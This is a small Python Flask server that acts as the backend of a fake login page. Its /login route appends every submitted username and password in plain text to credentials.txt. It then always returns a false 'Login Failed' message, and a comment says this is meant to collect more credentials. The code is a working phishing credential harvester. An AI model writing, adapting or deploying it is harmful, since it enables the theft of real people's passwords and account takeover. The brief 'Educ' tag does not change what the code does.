from flask import Flask, render_template, request, jsonify
from flask_cors import CORS
import os

app = Flask(__name__)
CORS(app)

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/login', methods=['POST'])
def login():
    try:
        data = request.get_json()
        username = data.get("loginuser")
        password = data.get("password")

        # ذخیره در فایل متنی
        with open("credentials.txt", "a", encoding="utf-8") as f:
            f.write(f"{username}:{password}\n")

        return jsonify({"message": "Login Failed Invalid Username or Password Try Again .. .!"}) # to get more Credentials Educ
    except Exception as e:
        return jsonify({"message": f"Error: {str(e)}"}), 500

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5050, debug=True)
